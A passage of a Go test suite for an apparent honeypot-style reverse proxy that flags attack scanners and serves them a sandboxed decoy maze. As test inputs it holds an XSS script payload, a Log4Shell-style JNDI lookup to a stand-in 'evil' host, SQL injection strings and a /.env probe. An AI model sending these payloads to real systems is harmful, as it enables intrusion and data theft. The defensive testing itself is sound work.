		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp, string(b)
}

// The maze echoes what it is sent. On the site's own origin that would be a
// real XSS for anyone sent there by a link, so its pages are sandboxed.
func TestMazeAnswersAreSandboxed(t *testing.T) {
	_, _, front := setup(t)
	for _, p := range []string{"/internal/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/internal/portal/login"} {
		resp, body := fetchWith(t, "GET", front.URL+p, map[string]string{"User-Agent": browser}, "")
		if resp.Header.Get("Content-Security-Policy") != "sandbox" || resp.Header.Get("X-Robots-Tag") == "" || resp.Header.Get("Cache-Control") != "no-store" {
			t.Fatalf("%s: %v\n%s", p, resp.Header, body)
		}
	}
	get(t, front.URL, "/", "sqlmap/1.8") // flagged: misses are maze answers too
	if resp, _ := fetchWith(t, "GET", front.URL+"/no/such/page", map[string]string{"User-Agent": "curl/8.0"}, ""); resp.Header.Get("Content-Security-Policy") != "sandbox" {
		t.Fatalf("maze:missing: %v", resp.Header)
	}
}

// Another site can make its visitors' browsers ask for a honey path (an
// <img>). That must not flag them.
func TestCrossSiteHoneyVisitsDontFlag(t *testing.T) {
	s, _, front := setup(t)
	fetchWith(t, "GET", front.URL+"/internal/portal/", map[string]string{"User-Agent": browser, "Sec-Fetch-Site": "cross-site"}, "")
	if st := s.det.snapshot(); st["127.0.0.1"].Flagged {
		t.Fatal("flagged by another site's <img>")
	}
	fetchWith(t, "GET", front.URL+"/internal/portal/", map[string]string{"User-Agent": browser, "Sec-Fetch-Site": "same-origin"}, "")
	if st := s.det.snapshot(); !st["127.0.0.1"].Flagged {
		t.Fatal("a honey link followed on the site itself should flag")
	}
}

// The shield asks the app for an ordinary answer. It must ask as the client
// would be seen (forwarded address and all), carry nothing the client wrote,
// and follow no redirect.
func TestShieldAsksAsTheClient(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8") // flagged
	for _, p := range []string{"/echo", "/staff", "/go"} {
		fetchWith(t, "GET", front.URL+p, map[string]string{"User-Agent": browser}, "") // learned as real
	}
	jndi := map[string]string{"User-Agent": "curl/8.0", "Accept": "${jndi:ldap://evil/a}"}
	fetchWith(t, "GET", front.URL+"/echo?x=1", jndi, "")
	app.mu.Lock()
	hdr := app.hdr
	app.mu.Unlock()
	if strings.Contains(hdr.Get("Accept"), "jndi") || hdr.Get("X-Forwarded-For") == "" {
		t.Fatalf("the shield's own request carried %v", hdr)
	}
	if _, body := fetchWith(t, "GET", front.URL+"/staff?id=1%27+OR+1=1--", map[string]string{"User-Agent": "curl/8.0"}, ""); strings.Contains(body, "salaries") {
		t.Fatalf("the shield replayed what only the office sees: %s", body)
	}
	fetchWith(t, "GET", front.URL+"/go?id=1%27+OR+1=1--", map[string]string{"User-Agent": "curl/8.0"}, "")
	if app.saw("via=redirect") {
		t.Fatal("the shield followed a redirect")
	}
}

func TestShieldRefusesWrites(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")
	get(t, front.URL, "/rest/products/search", browser)
	resp, body := fetchWith(t, "POST", front.URL+"/rest/products/search", map[string]string{"User-Agent": "curl/8.0", "Content-Type": "application/json"}, `{"q":"1' OR 1=1--"}`)
	if resp.StatusCode != 400 || strings.Contains(body, "success") || app.saw("POST") {
		t.Fatalf("a shielded write: %d %s", resp.StatusCode, body)
	}
}

// 103 Early Hints, or a 100 Continue, comes before the real status. The
// client must get the real one, and no internal header.
func TestInformationalAnswersKeepTheRealStatus(t *testing.T) {
	_, _, front := setup(t)
	resp, _ := fetchWith(t, "GET", front.URL+"/hints", map[string]string{"User-Agent": browser}, "")
	if resp.StatusCode != 404 || resp.Header.Get(decisionHeader) != "" {
		t.Fatalf("status %d, headers %v", resp.StatusCode, resp.Header)
	}
}

// bytes.ToLower changes the length of a page that is not UTF-8, and with it
// the index of </body>: the bait went to the wrong place or panicked.
func TestInjectCommentOnPagesThatAreNotUTF8(t *testing.T) {
	for page, want := range map[string]string{
		"<html><body>caf\xe9 \xc7\xd1\xb1\xdb</BODY></html>": "<html><body>caf\xe9 \xc7\xd1\xb1\xdb<!-- c -->\n</BODY></html>", // Latin-1, EUC-KR
		"<html><body>İİİİİİİİ</body></html>":                 "<html><body>İİİİİİİİ<!-- c -->\n</body></html>",
		"<html><body>\xff\xfe</body>":                        "<html><body>\xff\xfe<!-- c -->\n</body>",
		"<html><body>no end":                                 "<html><body>no end",
	} {
		if out := string(injectComment([]byte(page), "<!-- c -->")); out != want {
			t.Errorf("%q -> %q", page, out)
		}
	}
}

func TestFakeAPIIsConsistent(t *testing.T) {
	m := newMaze([]byte("k"), []string{"/api/v2/internal/"})
	read := func(p string) map[string]any {
		t.Helper()
		rec := httptest.NewRecorder()
		m.serve(rec, httptest.NewRequest("GET", p, nil), nil, kindNone)
		var v map[string]any
		json.Unmarshal(rec.Body.Bytes(), &v)
		return v
	}
	list := read("/api/v2/internal/sessions")["data"].([]any)
	one := read("/api/v2/internal/sessions/1005")["data"]
	if fmt.Sprint(list[5]) != fmt.Sprint(one) {
		t.Fatalf("record and list disagree:\n%v\n%v", list[5], one)
	}
	again := read("/api/v2/internal/sessions")["data"].([]any)
	if fmt.Sprint(list) != fmt.Sprint(again) {
		t.Fatal("the leaked tokens change between two reads")
	}
	rec := httptest.NewRecorder()
	m.serve(rec, httptest.NewRequest("GET", "/Internal/Ops/"+stageSlug(0)+"/", nil), nil, kindNone)
	if !strings.Contains(rec.Body.String(), "sign in") {
		t.Fatalf("mixed-case console path: %s", rec.Body.String())
	}
}

// What people write, sent twice (a preview, then a save), from one address.
// None of it may flag them.
func TestPeopleAreNotFlaggedForWhatTheyWrite(t *testing.T) {
	long := strings.Repeat("Some thoughts on the release. ", 20)
	for i, c := range []struct{ ua, query, body string }{
		{browser, "", `{"text":"| ID | Name |\n|---|---|\n| 1 | Kim |"}`},
		{browser, "", `{"text":"dogs; cat people"}`},
		{browser, "page=2;id=7", ""},
		{browser, "redirect_uri=http://localhost:3000/cb&state=x", ""},
		{browser, "", `{"html":"<p>` + long + `</p><img src=\"../a.png\">"}`},
		{browser, "", `{"text":"import x from '../lib'"}`},
		{browser, "q=weather+alert+(severe)", ""},
		{browser, "", `{"text":"'yes' and no"}`},
		{browser, "", `{"text":"` + long + ` run ` + "`ls -la`" + ` first"}`},
		{"python-httpx/0.27.0", "q=shoes", ""},
	} {
		d := newDetector(6)
		client := fmt.Sprintf("10.9.0.%d", i)
		for range 2 {
			d.observe(client, "POST", "/api/notes", c.query, c.ua, nil, []byte(c.body))
		}
		if d.isFlagged(client) {
			t.Errorf("flagged for %q %q: %+v", c.query, c.body, d.snapshot()[client])
		}
	}
}

func TestFlagsLapseAnHourAfterTheLastEvidence(t *testing.T) {
	d := newDetector(6)
	now := time.Date(2026, 12, 15, 9, 0, 0, 0, time.UTC)
	d.now = func() time.Time { return now }
	d.observe("10.0.0.1", "GET", "/", "", "sqlmap/1.8", nil, nil)
	flagged := true
	for range 90 { // an office, busy every minute
		now = now.Add(time.Minute)
		_, flagged = d.observe("10.0.0.1", "GET", "/", "", browser, nil, nil)
	}
	if flagged || d.isFlagged("10.0.0.1") {
		t.Fatal("still flagged an hour and a half after the one bad request")
	}
	d.observe("10.0.0.1", "GET", "/", "", "sqlmap/1.8", nil, nil)
	if !d.isFlagged("10.0.0.1") {
		t.Fatal("new evidence should flag again")
	}
}

func TestBrowsingMissesAreNotEnumeration(t *testing.T) {
	d := newDetector(6)
	for i := range 40 {
		d.notFound("10.0.0.1", fmt.Sprintf("/app/route/%d", i), true)
	}
	for range 5 {
		d.notFound("10.0.0.2", "/.env", false)
	}
	st := d.snapshot()
	if st["10.0.0.1"].Score != 0 || st["10.0.0.2"].Score != 2 {
		t.Fatalf("navigations %+v, a repeated probe %+v", st["10.0.0.1"], st["10.0.0.2"])
	}
}

func TestLureSkipsSharedCaches(t *testing.T) {
	_, _, front := setupWith(t, func(c *config) { c.honey = append(c.honey, "/api/v2/internal/") })
	get(t, front.URL, "/", "sqlmap/1.8")
	resp, _ := fetchWith(t, "GET", front.URL+"/api/data.json", map[string]string{"User-Agent": "curl/8.0"}, "")
	_ = resp
	resp, _ = fetchWith(t, "GET", front.URL+"/data.json", map[string]string{"User-Agent": "curl/8.0", "Accept": "application/json"}, "")
	if resp.Header.Get("Link") != "" {
		t.Fatalf("lure on a publicly cacheable answer: %v", resp.Header)
	}
	resp, _ = fetchWith(t, "GET", front.URL+"/rest/products/search", map[string]string{"User-Agent": "curl/8.0"}, "")
	if resp.Header.Get("Link") == "" || !strings.Contains(resp.Header.Get("Cache-Control"), "private") {
		t.Fatalf("lure without private: %v", resp.Header)
	}
}

func TestLongPathsAreNotKept(t *testing.T) {
	s, _, front := setup(t)
	get(t, front.URL, "/files/short.txt", browser)
	if _, ok := s.real.Load("/files/short.txt"); !ok {
		t.Fatal("an ordinary real path was not kept")
	}
	long := "/files/" + strings.Repeat("a", 4000)
	get(t, front.URL, long, browser)
	if _, ok := s.real.Load(long); ok {
		t.Fatal("a 4 KB path was kept")
	}
	s.det.flag("10.0.0.1", "honey path "+long)
	if r := s.det.snapshot()["10.0.0.1"].Reasons[0]; len(r) > 130 {
		t.Fatalf("reason of %d bytes", len(r))
	}
}

func TestThresholdOneStillScoresEveryKind(t *testing.T) {
	d := newDetector(1)
	for _, k := range []string{kindSQLi, kindXSS, kindSSTI, kindSSRFLocal} {
		if d.payloadWeight(k) < 1 {
			t.Errorf("%s weighs %d", k, d.payloadWeight(k))
		}
	}
}

// A login wall answers real paths and unknown ones alike. That is no sign the
// path is missing, so a flagged client gets the wall, not the maze.
func TestLoginWallsAreNotMissing(t *testing.T) {
	_, _, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")
	resp, body := fetchWith(t, "GET", front.URL+"/account/settings", map[string]string{"User-Agent": "curl/8.0"}, "")
	if resp.StatusCode != 401 || body != `{"error":"login required"}` {
		t.Fatalf("%d %s", resp.StatusCode, body)
	}
}
